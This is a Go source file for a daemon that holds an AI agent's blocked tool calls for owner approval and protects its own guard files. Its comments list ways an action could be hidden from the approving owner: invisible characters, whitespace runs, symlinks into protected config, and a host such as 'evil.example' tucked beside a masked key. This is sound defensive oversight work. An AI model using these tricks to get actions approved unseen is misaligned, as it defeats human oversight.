// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 Hassan Khurram

package daemon

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync"
	"time"
	"unicode"
	"unicode/utf8"

	clicore "github.com/share2us/cli-core"
	"github.com/share2us/cli-core/daemonctl"
)

// Owner approvals for actions the guard refuses in a delivered task (ADR-052, owner
// 2026-11-26). The hook asks the daemon; the daemon checks the agent's grants, else files a
// request with the API (the owner gets an email and a portal alert) and the hook holds the
// command for a few minutes. A late approval continues the task in the same session.

// approvalClient is the part of the cli-core client the approvals flow needs.
type approvalClient interface {
	CreateApproval(ctx context.Context, in clicore.ApprovalRequest) (string, string, bool, error)
	GetApproval(ctx context.Context, id string) (clicore.ApprovalState, error)
	ConsumeApproval(ctx context.Context, id string) error
	ContinueApproval(ctx context.Context, id string) (string, error)
	ListActionGrants(ctx context.Context) ([]clicore.ActionGrant, error)
}

// approvalCanceller withdraws this device's own pending request (cli-core CancelApproval). Kept apart from
// approvalClient so a client without it still asks the owner; withdrawing is best effort.
type approvalCanceller interface {
	CancelApproval(ctx context.Context, id string) error
}

// The real client must withdraw: without this, a cli-core without CancelApproval would build and never withdraw.
var _ approvalCanceller = (*clicore.Client)(nil)

// leaveApproval: a hosted prompt stops waiting on approval id. The last hosted prompt to leave one a hosted prompt
// filed withdraws it when withdraw is set (it stopped without an answer): nothing would use a late answer, and the
// same action asked by a later turn would otherwise join it and be refused as taken by another turn. A request the
// guard hook joined is left pending, since the hook may park it and continue its task on a late approval. It reports
// whether the request was withdrawn: false when others still wait, it was not a hosted prompt's, the server refused
// (already answered) or is older, or the client cannot cancel.
func (rt *Runtime) leaveApproval(ctx context.Context, id string, withdraw bool) bool {
	s := rt.approvals()
	s.mu.Lock()
	s.waiters[id]--
	last := s.waiters[id] <= 0
	_, hookJoined := s.hookJoined[id]
	ours := s.filed[id] && !hookJoined
	if last {
		delete(s.waiters, id)
		delete(s.filed, id)
		delete(s.hookJoined, id)
	}
	s.mu.Unlock()
	if !withdraw || !last || !ours || id == "" {
		return false
	}
	ac, _, ok := rt.approvalAPI()
	if !ok {
		return false
	}
	c, ok := ac.(approvalCanceller)
	if !ok {
		return false
	}
	// Noted before the server is told, so an ask that polls it while the withdraw is on its way reads "withdrawn";
	// taken back if the server refuses (it was answered).
	now := time.Now()
	s.mu.Lock()
	for k, at := range s.withdrawn {
		if now.Sub(at) > parkedLifetime {
			delete(s.withdrawn, k)
		}
	}
	s.withdrawn[id] = now
	s.mu.Unlock()
	bg := context.WithoutCancel(ctx)
	attempt := func() error {
		ctx, cancel := context.WithTimeout(bg, 10*time.Second)
		defer cancel()
		return c.CancelApproval(ctx, id)
	}
	unnote := func() {
		s.mu.Lock()
		delete(s.withdrawn, id)
		s.mu.Unlock()
	}
	// refused: the server would not withdraw it. It may be withdrawn already (an earlier try reached the server but
	// its answer was lost) or ran out: then it stays noted. Otherwise it was answered, or is not this device's.
	refused := func() bool {
		ctx, cancel := context.WithTimeout(bg, 10*time.Second)
		defer cancel()
		if st, err := ac.GetApproval(ctx, id); err == nil && st.Status == "expired" {
			return true
		}
		unnote()
		return false
	}
	err := attempt()
	if err == nil {
		return true
	}
	if !retryableWithdraw(err) {
		return refused()
	}
	// The server could not be reached (or failed): keep trying for a little while in the background, so a dropped
	// call does not leave the stale request pending. The prompt goes on as if it was not withdrawn. A try is skipped
	// once anyone waits on the request again (a hosted prompt or the hook joined it meanwhile).
	retries := withdrawRetries
	go func() {
		for _, wait := range retries {
			time.Sleep(wait)
			s.mu.Lock()
			_, hookJoined := s.hookJoined[id]
			rejoined := s.waiters[id] > 0 || hookJoined
			s.mu.Unlock()
			if rejoined {
				break
			}
			err := attempt()
			if err == nil {
				return
			}
			if !retryableWithdraw(err) {
				refused()
				return
			}
		}
		unnote()
	}()
	return false
}

// withdrawRetries are the waits before each further try of a withdraw the server did not get.
var withdrawRetries = []time.Duration{2 * time.Second, 10 * time.Second, 30 * time.Second}

// retryableWithdraw: the withdraw may not have reached the server (a network error, or a server error), unlike a
// refusal (4xx: already answered, or not this device's request).
func retryableWithdraw(err error) bool {
	var apiErr *clicore.APIError
	if errors.As(err, &apiErr) {
		return apiErr.Status >= 500
	}
	return true
}

var (
	grantCacheFor  = 30 * time.Second
	parkedPoll     = 10 * time.Second
	parkedLifetime = 24 * time.Hour
)

// ActionText is what an approval and a grant are about: a Bash command, a tool on a path, a URL or
// search, or else the tool with its whole input. A tool's name alone made an approval for one
// WebFetch (or one message to one recipient) cover every later call of that tool.
func ActionText(tool string, input map[string]any) string {
	if cmd, ok := input["command"].(string); ok && tool == "Bash" {
		// Leaving the sandbox changes what the same command can do, so it is a different action.
		if off, _ := input["dangerouslyDisableSandbox"].(bool); off {
			return strings.TrimSpace(cmd) + outsideSandboxTag
		}
		return strings.TrimSpace(cmd)
	}
	switch tool {
	case "WebFetch":
		// The prompt only says what to take from the page; the URL is what is fetched.
		if u, ok := input["url"].(string); ok && u != "" {
			return tool + " " + u
		}
	case "WebSearch":
		if q, ok := input["query"].(string); ok && q != "" && len(input) == 1 {
			return tool + " " + q
		}
	}
	// Claude's own file tools are about a path. An MCP tool's other arguments (a message, a
	// recipient) matter as much as a path, so it gets its whole input below.
	// Glob's and Grep's patterns (and LS's ignore list) decide what they list or return (`/etc/**`, a search for
	// private keys), so they are about their whole input too.
	if !strings.HasPrefix(tool, "mcp__") && !wholeInputTools[tool] {
		for _, k := range []string{"file_path", "notebook_path", "path"} {
			if p, ok := input[k].(string); ok && p != "" {
				return tool + " " + p + contentTag(tool, input, k)
			}
		}
	}
	if len(input) == 0 {
		return tool
	}
	// json.Marshal sorts map keys, so the same input always gives the same text and hash.
	b, err := json.Marshal(input)
	if err != nil {
		return tool + " (input not readable)"
	}
	return tool + " " + string(b)
}

// contentTag binds a file edit's approval to what it writes: `Write /p/run.sh` alone let one approved write cover any
// later content in that file. The owner can't read the content in an approval, but the approval no longer covers
// different content. A path-prefix grant (a pattern the owner chose) still covers any content under it.
func contentTag(tool string, input map[string]any, pathKey string) string {
	if !fileEditTools[tool] {
		return ""
	}
	rest := make(map[string]any, len(input))
	for k, v := range input {
		if k != pathKey {
			rest[k] = v
		}
	}
	if len(rest) == 0 {
		return ""
	}
	b, err := json.Marshal(rest)
	if err != nil {
		return " (content not readable)"
	}
	// The full digest: a short one could be matched by a second, harmful content made to share it.
	sum := sha256.Sum256(b)
	return " (content " + hex.EncodeToString(sum[:]) + ")"
}

const outsideSandboxTag = " (outside the sandbox)"

// pathGrantTools: tools whose grants are folder or file paths.
var pathGrantTools = map[string]bool{"Read": true, "Edit": true, "Write": true, "MultiEdit": true, "NotebookEdit": true,
	"NotebookRead": true, "LS": true, "Glob": true, "Grep": true}

var wholeInputTools = map[string]bool{"Glob": true, "Grep": true, "LS": true}

// contentSuffix is the exact tag contentTag adds, at the very end of a file edit's action.
var contentSuffix = regexp.MustCompile(` \(content [0-9a-f]{64}\)$`)

// ActionHash identifies an action exactly without sending it anywhere.
func ActionHash(tool, text string) string {
	sum := sha256.Sum256([]byte(tool + "\x00" + text))
	return hex.EncodeToString(sum[:])
}

// maxActionDisplay is the longest action the owner is asked about (the API cuts what it stores at
// 2000 characters, and a cut text would be approved by the hash of what the owner never saw).
const maxActionDisplay = 2000

// actionDisplay is what the owner is shown. It must show the whole action, since the approval and
// any grant cover exactly that: a word that looks like a secret is replaced by [secret], characters
// that render invisibly or reorder text are shown as <U+XXXX>, and an action that can't be shown
// that way (too long, or a secret spread over several words) is not sent for approval at all.
func actionDisplay(text string) (string, string) {
	if utf8.RuneCountInString(text) > 2*maxActionDisplay {
		return "", fmt.Sprintf("it is longer than the %d characters the owner can be shown", maxActionDisplay)
	}
	// Text that looks like one of the display's own markers is escaped first, so a literal `<200 spaces>` (a shell
	// redirect) or `[secret]` can't pass for one.
	shown := lookalikeMarker.ReplaceAllStringFunc(text, func(m string) string {
		if m[0] == '<' {
			return "<U+003C>" + m[1:]
		}
		return "<U+005B>" + m[1:]
	})
	if hasSecret(text) {
		text = shown
		// The scanner gives no positions, and each scan costs tens of milliseconds, so only the
		// words long enough to be a credential are checked one by one; a final scan of the whole
		// text catches whatever that misses, and then nothing is sent.
		var words []string
		checked := 0
		for _, w := range splitWords(text) {
			if len(w) >= minSecretWord && checked < maxSecretWords && !isSpace(w) {
				checked++
				if hasSecret(w) {
					m, ok := maskWord(w)
					if !ok {
						return "", "it contains what looks like a secret next to other text, which the owner could not be shown"
					}
					w = m
				}
			}
			words = append(words, w)
		}
		shown = strings.Join(words, "")
		if hasSecret(shown) {
			return "", "it contains what looks like a secret, and the owner could not be shown the rest of it"
		}
	}
	// Long blank runs can push the rest of a command out of a notification or an email preview: say how long they are.
	shown = blankLines.ReplaceAllStringFunc(shown, func(m string) string {
		return fmt.Sprintf("\n<%d blank lines>\n", strings.Count(m, "\n")-1)
	})
	shown = blankRun.ReplaceAllStringFunc(shown, func(m string) string {
		return fmt.Sprintf("<%d spaces>", len(m))
	})
	var b strings.Builder
	for _, r := range shown {
		switch {
		case r == '\n' || r == '\t':
			b.WriteRune(r)
		case hiddenRune(r):
			fmt.Fprintf(&b, "<U+%04X>", r)
		default:
			b.WriteRune(r)
		}
	}
	shown = b.String()
	if utf8.RuneCountInString(shown) > maxActionDisplay {
		return "", fmt.Sprintf("it is longer than the %d characters the owner can be shown", maxActionDisplay)
	}
	return shown, ""
}

// hiddenRune: a character that may render as nothing, as blank, as part of its neighbour, or reorder the text around
// it. Anything not plainly printable is shown by its code.
func hiddenRune(r rune) bool {
	if r == ' ' {
		return false
	}
	if r == utf8.RuneError || !unicode.IsPrint(r) || unicode.In(r, unicode.Mn, unicode.Me, unicode.Cf, unicode.Zs, unicode.Zl, unicode.Zp,
		unicode.Variation_Selector, unicode.Other_Default_Ignorable_Code_Point) {
		return true
	}
	switch r {
	case 0x115F, 0x1160, 0x3164, 0xFFA0, 0x2800, 0x034F, 0x180E:
		return true
	}
	return false
}

// splitWords splits text into words and the whitespace between them, keeping both, so joining them gives text back.
func splitWords(text string) []string {
	var out []string
	start := 0
	for i, r := range text {
		if i == 0 {
			continue
		}
		prev, _ := utf8.DecodeLastRuneInString(text[:i])
		if unicode.IsSpace(prev) != unicode.IsSpace(r) {
			out = append(out, text[start:i])
			start = i
		}
	}
	if start < len(text) {
		out = append(out, text[start:])
	}
	return out
}

func isSpace(w string) bool {
	return strings.TrimSpace(w) == ""
}

var (
	lookalikeMarker = regexp.MustCompile(`<(?:U\+[0-9A-Fa-f]+|\d+ (?:spaces|blank lines))>|\[secret\]`)
	blankLines      = regexp.MustCompile(`\n[ \t\r]*(?:\n[ \t\r]*){2,}\n`)
	blankRun        = regexp.MustCompile(`[ \t]{20,}`)
)

const (
	minSecretWord  = 12
	maxSecretWords = 20
)

// maskableSecretWord is a word that is a credential and nothing else: an optional `NAME=` / `--name=` / `name:` before a
// token (quoted or not) of characters a credential uses. A word holding anything else (`;`, `|`, `$`, a second
// command, a JSON field after the secret) can't be masked without hiding that from the owner.
// The token may not hold `/` or `.`: a host or a path written next to a key (`evil.example/AKIA...`) would vanish into
// [secret]. A credential that uses them (base64 with `/`, a JWT) is refused instead.
// It may not start with `-` or `+` either: `-i-<key>` or `+<key>` would hide a flag or a forced push.
// Nor `=` or `+`: `--opt=exec=<key>` would hide the `exec=` inside [secret].
var maskableSecretWord = regexp.MustCompile(`^((?:--?)?[A-Za-z_][A-Za-z0-9_.-]*[=:])?(['"]?)([A-Za-z0-9_][A-Za-z0-9_-]*)(['"]?)$`)

// maskWord replaces the credential in a word by [secret], keeping a `KEY=` or `--token=` name so the owner sees what
// is being set. It refuses (false) a word that holds anything besides the credential.
func maskWord(w string) (string, bool) {
	m := maskableSecretWord.FindStringSubmatch(w)
	if m == nil || m[2] != m[4] || strings.Contains(m[3], "..") || strings.Contains(m[3], "//") {
		return "", false
	}
	if m[1] != "" && hasSecret(m[1]) {
		return "", false
	}
	return m[1] + m[2] + "[secret]" + m[4], true
}

// scanSecrets is clicore.ScanBytesForSecrets with the daemon's options. Every daemon scan goes through it. Approval
// checks call it concurrently (hooks of parallel tool calls, a hosted session's permission prompts); cli-core is safe
// for that since v0.98.1.
func scanSecrets(b []byte) (clicore.SecretScanResult, error) {
	return clicore.ScanBytesForSecrets(b, clicore.SecretScanOptions{})
}

// hasSecret fails closed: text the scanner can't read (a NUL byte, invalid UTF-8, an error) counts as a secret.
func hasSecret(s string) bool {
	if s == "" {
		return false
	}
	res, err := scanSecrets([]byte(s))
	return err != nil || res.Skipped || res.Truncated || len(res.Findings) > 0
}

// selfProtectedGlob: path p matches a selfProtection Edit glob.
func selfProtectedGlob(p string) bool {
	for _, rule := range selfProtection {
		if spec, ok := strings.CutPrefix(rule, "Edit("); ok && globMatch(strings.TrimSuffix(spec, ")"), p) {
			return true
		}
	}
	return false
}

// selfProtectionEdit: rule is one of selfProtection's Edit globs, which protectedProjectPath judges (from the project
// root) instead of a plain match on the absolute path.
func selfProtectionEdit(rule string) bool {
	return strings.HasPrefix(rule, "Edit(") && slices.Contains(selfProtection, rule)
}

// protectedProjectPath: p (absolute, or relative to cwd) is a file no approval may change: a selfProtection Edit glob
// or the Share2Us config folder, matched against the path as spelled, made absolute and where it leads (a link in the
// project to `.claude/settings.json` is that file). The globs are matched from the bound project's root.
func protectedProjectPath(project, cwd, p string) bool {
	if p == "" {
		return false
	}
	cands := []string{p}
	abs := p
	if !filepath.IsAbs(abs) && cwd != "" {
		abs = filepath.Join(cwd, abs)
	}
	if filepath.IsAbs(abs) {
		cands = append(cands, abs, resolveForMatch(abs))
		// A link whose target does not exist yet is not resolved above, but writing through it creates that target
		// (`cp x notes` with notes -> .claude/settings.json): follow the link text itself, a few hops.
		cur := abs
		for i := 0; i < 8; i++ {
			fi, err := os.Lstat(cur)
			if err != nil || fi.Mode()&os.ModeSymlink == 0 {
				break
			}
			target, err := os.Readlink(cur)
			if err != nil {
				break
			}
			if !filepath.IsAbs(target) {
				target = filepath.Join(filepath.Dir(cur), target)
			}
			cur = filepath.Clean(target)
			cands = append(cands, cur, resolveForMatch(cur))
		}
	}
	// The globs are judged from the project root for a path inside it (a project inside a Claude worktree,
	// `/repo/.claude/worktrees/wt`, owns its files), and whole for a path outside it.
	roots := []string{}
	if project != "" {
		roots = append(roots, filepath.Clean(project))
		if r, err := filepath.EvalSymlinks(project); err == nil {
			roots = append(roots, r)
		}
	}
	for _, c := range cands {
		match := c
		if filepath.IsAbs(c) {
			for _, root := range roots {
				if rel, err := filepath.Rel(root, filepath.Clean(c)); err == nil && rel != ".." &&
					!strings.HasPrefix(rel, ".."+string(filepath.Separator)) && !filepath.IsAbs(rel) {
					match = rel
					break
				}
			}
		}
		if selfProtectedGlob(match) {
			return true
		}
	}
	if cfg, err := userConfigDir(); err == nil && cfg != "" && inConfigDir(filepath.Join(cfg, "share2us"), cwd, p) {
		return true
	}
	return false
}

// readOnlyPrograms: programs that only read the files they name, so a protected file (protectedProjectPath) among
// their words is read, not changed. git counts with a reading subcommand only (readOnlyGitSubs).
var readOnlyPrograms = map[string]bool{"cat": true, "head": true, "tail": true, "less": true, "more": true, "wc": true,
	"stat": true, "file": true, "ls": true, "tree": true, "grep": true, "egrep": true, "fgrep": true, "rg": true,
	"ag": true, "ack": true, "diff": true, "cmp": true, "md5sum": true, "sha1sum": true, "sha256sum": true,
	"bat": true, "jq": true, "du": true}

var readOnlyGitSubs = map[string]bool{"log": true, "show": true, "diff": true, "ls-files": true, "grep": true,
	"shortlog": true}

// writesProtected: a command's word could change a protected file: the program is not a reader and the word, or a
// file directly inside it (`cp x .claude`, `mv a .github/workflows`), is protected.
func writesProtected(place grantPlace, prog, gitSub, w string) bool {
	if readOnlyPrograms[prog] || prog == "git" && readOnlyGitSubs[gitSub] {
		return false
	}
	cwd := place.cwd
	if cwd == "" {
		cwd = place.project // unknown folder: judged from the project, as privatePathWord does
	}
	for _, tok := range optionTokens(w) {
		if protectedProjectPath(place.project, cwd, tok) || protectedProjectPath(place.project, cwd, filepath.Join(tok, "x")) {
			return true
		}
	}
	return false
}

// SelfProtected: refusals no approval can lift (the guard protecting itself and Git).
func SelfProtected(cwd, tool string, input map[string]any) bool {
	for _, rule := range selfProtection {
		if !selfProtectionEdit(rule) && ruleMatches(rule, tool, input) {
			return true
		}
	}
	if tool == "Agent" || tool == "Task" {
		return true
	}
	if fileEditTools[tool] {
		cfg, cfgErr := userConfigDir()
		for _, p := range editPaths(input) {
			if insideGitMetadata(cwd, p) || protectedProjectPath(cwd, cwd, p) {
				return true
			}
			// The bindings, agent policies and guard files, wherever this platform keeps them (the glob rule only
			// knows the Linux default). Same normalisation as the globs: cleaned, case-insensitive, relative to cwd.
			if cfgErr == nil && inConfigDir(filepath.Join(cfg, "share2us"), cwd, p) {
				return true
			}
		}
	}
	return false
}

// inConfigDir: is p (absolute, or relative to cwd) the directory dir or inside it? Compared after resolving symlinks
// (a project link into the config dir, a symlinked $HOME) and with the same normalisation as the globs.
func inConfigDir(dir, cwd, p string) bool {
	if !filepath.IsAbs(p) {
		p = filepath.Join(cwd, p)
	}
	for _, d := range []string{dir, resolveForMatch(dir)} {
		for _, f := range []string{p, resolveForMatch(p)} {
			nd, nf := strings.ToLower(normalizeMatchPath(d)), strings.ToLower(normalizeMatchPath(f))
			if nf == nd || strings.HasPrefix(nf, strings.TrimRight(nd, "/")+"/") {
				return true
			}
		}
	}
	return false
}

// resolveForMatch resolves the symlinks of the longest existing prefix of p, or returns p when that fails.
func resolveForMatch(p string) string {
	if r, err := resolvedOrParent(p); err == nil {
		return r
	}
	return p
}

type parkedApproval struct {
	ID, Session, RequestID, AgentID, Display string
	Since                                    time.Time
}

type approvalState struct {
	mu       sync.Mutex
	grants   []clicore.ActionGrant
	grantsAt time.Time
	parked   map[string]parkedApproval
	senders  map[string]string // request -> sender label, for the owner's email
	headless map[string]string // session -> the request running headless in it (one at a time)
	// Hosted prompts waiting on an approval (see leaveApproval): how many wait on each, which ones a hosted prompt
	// filed, and which of those the guard hook joined.
	waiters    map[string]int
	filed      map[string]bool
	hookJoined map[string]time.Time // when the hook joined it; kept parkedLifetime at most
	// withdrawn: requests this service withdrew, and when; reported as "withdrawn" (not "expired") to an ask still
	// polling one, so that ask asks again instead of refusing (a hook join can race the withdraw).
	withdrawn map[string]time.Time
	// The bridge's client, runners and deps, for continuations started by the watcher.
	client  AgentClient
	runners map[string]AgentRunner
	deps    Deps
}

func (rt *Runtime) approvals() *approvalState {
	rt.approvalsOnce.Do(func() {
		rt.approvalsState = &approvalState{parked: map[string]parkedApproval{}, senders: map[string]string{},
			waiters: map[string]int{}, filed: map[string]bool{}, hookJoined: map[string]time.Time{},
			withdrawn: map[string]time.Time{}}
	})
	return rt.approvalsState
}

func (rt *Runtime) noteHopSender(requestID, label string) {
	s := rt.approvals()
	s.mu.Lock()
	defer s.mu.Unlock()
	if len(s.senders) > 500 {
		s.senders = map[string]string{}
	}
	s.senders[requestID] = label
}

func (rt *Runtime) approvalAPI() (approvalClient, AgentClient, bool) {
	s := rt.approvals()
	s.mu.Lock()
	c := s.client
	s.mu.Unlock()
	ac, ok := apiClient(c).(approvalClient)
	return ac, c, ok
}

// apiClient is the plain API client under the bridge's wrappers. The bridge hands out a
// sealingClient (Secure task replies, ADR-053), which embeds only the AgentClient interface:
// asserting the approval or consent methods on the wrapper fails, and every blocked action was
// silently denied instead of asking the owner (2026-11-27 to 2026-11-29).
func apiClient(c AgentClient) AgentClient {
	for {
		w, ok := c.(sealingClient)
		if !ok {
			return c
		}
		c = w.AgentClient
	}
}

// grantCovers reports whether an active grant lets agentID run this action.
func (rt *Runtime) grantCovers(ctx context.Context, agentID string, place grantPlace, tool, text string) bool {
	ac, _, ok := rt.approvalAPI()
	if !ok || agentID == "" {
		return false
	}
	s := rt.approvals()
	s.mu.Lock()
	stale := time.Since(s.grantsAt) > grantCacheFor
	s.mu.Unlock()
	if stale {
		if gs, err := ac.ListActionGrants(ctx); err == nil {
			s.mu.Lock()
			s.grants, s.grantsAt = gs, time.Now()
			s.mu.Unlock()
		}
	}
	hash := ActionHash(tool, text)
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, g := range s.grants {
		if g.AgentID != agentID || (g.ExpiresAt != nil && !g.ExpiresAt.After(time.Now())) {
			continue
		}
		switch {
		case g.Scope == "all":
			return true
		case g.Scope == "command" && g.CommandHash == hash && exactActionAllowed(place, tool, text):
			// The same command, but where it runs and where its files lead now still count.
			return true
		case g.Scope == "command" && g.Pattern != "" && grantPrefixCovers(place, tool, g.Pattern, text):
			return true
		}
	}
	return false
}

func (rt *Runtime) forgetGrants() {
	s := rt.approvals()
	s.mu.Lock()
	s.grantsAt = time.Time{}
	s.mu.Unlock()
}

// approvalControl serves the hook's approval ops.
func (rt *Runtime) approvalControl(req daemonctl.Request) (daemonctl.Response, bool) {
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	switch req.Op {
	case "approval-check":
		return rt.approvalCheck(ctx, req.Args), true
	case "approval-status":
		return rt.approvalStatusOp(ctx, req.Args["id"]), true
	case "consent-request":
		return rt.consentRequestOp(ctx, req.Args), true
	case "consent-status":
		return rt.consentStatusOp(ctx, req.Args["id"]), true
	case "run-request", "run_request":
		return rt.runRequestOp(ctx, req.Args), true
	case "approval-park":
		rt.parkApproval(req.Args["id"], req.Args["session"])
		return daemonctl.Response{OK: true}, true
	}
	return daemonctl.Response{}, false
}

func jsonResp(v any) daemonctl.Response {
	b, _ := json.Marshal(v)
	return daemonctl.Response{OK: true, Data: b}
}

// approvalCheck: "allow" (a grant covers it), or "pending" with the request it filed.
func (rt *Runtime) approvalCheck(ctx context.Context, args map[string]string) daemonctl.Response {
	session, tool, text, reason := args["session"], args["tool"], args["text"], args["reason"]
	list, _ := LoadBindings()
	b, bound := BindingForSession(list, session)
	if !bound || b.AgentID == "" {
		return jsonResp(map[string]string{"decision": "deny"})
	}
	// Strict when the hook says so or a hop in this session is strict (either only narrows what a grant covers).
	_, hopStrict := rt.hub().guarded(session)
	place := grantPlace{project: b.Project, cwd: args["cwd"], strict: hopStrict || args["strict"] == "1"}
	if rt.grantCovers(ctx, b.AgentID, place, tool, text) {
		return jsonResp(map[string]string{"decision": "allow"})
	}
	ac, client, ok := rt.approvalAPI()
	if !ok {
		return jsonResp(map[string]string{"decision": "deny"})
	}
	requestID := ""
	s := rt.approvals()
	if explicit, ok := args["for_request"]; ok {
		// The caller knows whose turn asked (a hosted session): "" is the owner's own turn, never a delivered request
		// that happens to be settling.
		requestID = explicit
	} else {
		requestID = rt.hub().activeRequest(session)
		s.mu.Lock()
		if requestID == "" {
			requestID = s.headless[session]
		}
		s.mu.Unlock()
	}
	s.mu.Lock()
	sender := s.senders[requestID]
	s.mu.Unlock()
	display, why := actionDisplay(text)
	if why != "" {
		return jsonResp(map[string]string{"decision": "deny", "error": "not sent to the owner for approval: " + why})
	}
	id, url, created, err := ac.CreateApproval(ctx, clicore.ApprovalRequest{
		AgentID: b.AgentID, SessionID: session, RequestID: requestID, SenderLabel: sender,
		Tool: tool, DisplayText: display, CommandHash: ActionHash(tool, text), Reason: reason,
	})
	if err != nil {
		return jsonResp(map[string]string{"decision": "deny", "error": err.Error()})
	}
	if !created {
		// The server reuses a pending approval for the same action. A hosted prompt (explicit for_request) joins only
		// its own turn's: one filed for another request or for the owner's own turn would be credited to the wrong
		// turn. The guard hook keeps joining across requests as before (a task resent as a new request joins its
		// earlier, parked ask), but an ask for a delivered request and one for no request never share an approval:
		// the owner approving one did not mean the other, and the request's own task would never be continued.
		st, gerr := ac.GetApproval(ctx, id)
		_, explicit := args["for_request"]
		switch {
		case gerr != nil && explicit:
			return jsonResp(map[string]string{"decision": "deny", "error": "the owner's earlier ask for the same action could not be checked"})
		case gerr != nil:
			// The hook joins as before: it holds, and parks the ask if the owner does not answer in time.
		case explicit && st.RequestID != requestID, !explicit && (requestID == "") != (st.RequestID == ""):
			return jsonResp(map[string]string{"decision": "deny", "error": approvalTakenError})
		}
	}
	if _, hosted := args["for_request"]; hosted {
		// A hosted prompt now waits on it, and calls leaveApproval when it stops.
		s.mu.Lock()
		s.waiters[id]++
		if created {
			s.filed[id] = true
		}
		s.mu.Unlock()
	} else if !created {
		// Recorded whether or not a hosted prompt's filing is recorded yet (it may be between creating the request
		// and recording it), so that prompt never withdraws a request the hook waits on.
		now := time.Now()
		s.mu.Lock()
		for k, at := range s.hookJoined {
			if now.Sub(at) > parkedLifetime {
				delete(s.hookJoined, k)
			}
		}
		s.hookJoined[id] = now
		s.mu.Unlock()
	}
	if created && requestID != "" {
		_ = client.AgentReportResult(ctx, requestID, "running",
			"Waiting for the target's owner to allow `"+display+"` (asked by email and in the Share2Us portal).")
	}
	if created {
		// The owner may be at this machine: tell them here too.
		what := "An agent task wants to run "
		if requestID == "" && args["owner_turn"] == "1" {
			what = "Your hosted Claude session wants to run "
		}
		rt.notify("Share2Us: approval needed", what+display+". Approve or decline: "+url)
	}
	out := map[string]string{"decision": "pending", "id": id, "url": url, "display": display, "agent": b.AgentID, "request": requestID}
	if created {
		out["created"] = "1" // this ask filed it: it may withdraw it when it stops waiting
	}
	return jsonResp(out)
}

// approvalTakenError is approvalCheck's refusal when the same action already waits for the owner for another turn.
const approvalTakenError = "the same action is already waiting for the owner's answer for another turn; try it again once that is answered"

// approvalStatusOp polls one request; a fresh approval refreshes grants, and a once-approval
// is used up here so it can't run twice.
func (rt *Runtime) approvalStatusOp(ctx context.Context, id string) daemonctl.Response {
	ac, _, ok := rt.approvalAPI()
	if !ok || id == "" {
		return jsonResp(map[string]string{"status": "unknown"})
	}
	st, err := ac.GetApproval(ctx, id)
	if err != nil {
		return jsonResp(map[string]string{"status": "unknown"})
	}
	if st.Status == "approved" {
		rt.forgetGrants()
		if st.Scope == "once" {
			// One run per once-approval: the server may hand the same approval to several identical asks, and only
			// the one whose consume succeeds runs.
			if st.Consumed {
				return jsonResp(map[string]string{"status": "used"})
			}
			if err := ac.ConsumeApproval(ctx, id); err != nil {
				return jsonResp(map[string]string{"status": "used"})
			}
		}
	}
	status := st.Status
	if status == "expired" {
		s := rt.approvals()
		s.mu.Lock()
		if _, ok := s.withdrawn[id]; ok {
			status = "withdrawn" // this service withdrew it: whoever still polls it may ask again
		}
		s.mu.Unlock()
	}
	return jsonResp(map[string]string{"status": status, "scope": st.Scope, "note": st.Note})
}

// parkApproval: the hold ran out; watch the request and continue the task when it's allowed.
func (rt *Runtime) parkApproval(id, session string) {
	if id == "" {
		return
	}
	s := rt.approvals()
	s.mu.Lock()
	defer s.mu.Unlock()
	s.parked[id] = parkedApproval{ID: id, Session: session, Since: time.Now()}
}

// watchParkedApprovals continues a task whose blocked action was allowed after the hold.
func (rt *Runtime) watchParkedApprovals(ctx context.Context) {
	t := time.NewTicker(parkedPoll)
	defer t.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-t.C:
		}
		s := rt.approvals()
		s.mu.Lock()
		todo := make([]parkedApproval, 0, len(s.parked))
		for _, p := range s.parked {
			todo = append(todo, p)
		}
		s.mu.Unlock()
		for _, p := range todo {
			rt.checkParked(ctx, p)
		}
	}
}

func (rt *Runtime) checkParked(ctx context.Context, p parkedApproval) {
	ac, client, ok := rt.approvalAPI()
	if !ok {
		return
	}
	drop := func() {
		s := rt.approvals()
		s.mu.Lock()
		delete(s.parked, p.ID)
		s.mu.Unlock()
	}
	if time.Since(p.Since) > parkedLifetime {
		drop()
		return
	}
	st, err := ac.GetApproval(ctx, p.ID)
	if err != nil {
		return
	}
	switch st.Status {
	case "pending":
		return
	case "approved":
		drop()
		rt.forgetGrants()
		if st.Scope == "once" {
			if st.Consumed || ac.ConsumeApproval(ctx, p.ID) != nil {
				return // used by another ask of the same action: it must not run a second time here
			}
		}
		requestID, err := ac.ContinueApproval(ctx, p.ID)
		if err != nil || requestID == "" {
			return
		}
		rt.continueAfterApproval(ctx, client, p.Session, requestID, st)
	default:
		drop()
	}
}

// continueAfterApproval delivers a local continuation into the session that was blocked, as
// part of the same request, so its answer goes back to the original sender.
func (rt *Runtime) continueAfterApproval(ctx context.Context, client AgentClient, session, requestID string, st clicore.ApprovalState) {
	list, _ := LoadBindings()
	b, ok := BindingForSession(list, session)
	if !ok {
		return
	}
	s := rt.approvals()
	s.mu.Lock()
	runner := s.runners[b.Tool]
	deps := s.deps
	s.mu.Unlock()
	if runner == nil {
		return
	}
	scope := map[string]string{"once": "once", "command": fmt.Sprintf("for %d minutes", st.Minutes),
		"all": fmt.Sprintf("everything, for %d minutes", st.Minutes), "always": "always"}[st.Scope]
	text := fmt.Sprintf("Your owner has now allowed the action that was blocked (%s). Continue the task from request %s where it stopped, and give your final answer; it goes back to the sender.", scope, requestID)
	if note := strings.TrimSpace(st.Note); note != "" {
		text += " Your owner's note: " + note
	}
	req := clicore.AgentRequest{ID: requestID, Tool: b.Tool, TargetSessionID: session, SenderDeviceID: "share2us-approval"}
	rt.holdInject(ctx, client, runner, deps, req, text, text, "Share2Us (owner approval)", b.Project)
}

// runningHeadless notes the request a headless run serves, so an approval its hook files is
// tied to that request (status for the sender, continuation after a late approval).
func (rt *Runtime) runningHeadless(session, requestID string) func() {
	s := rt.approvals()
	s.mu.Lock()
	if s.headless == nil {
		s.headless = map[string]string{}
	}
	s.headless[session] = requestID
	s.mu.Unlock()
	return func() {
		s.mu.Lock()
		if s.headless[session] == requestID {
			delete(s.headless, session)
		}
		s.mu.Unlock()
	}
}

// setApprovalBridge records what continuations need; called when the bridge starts.
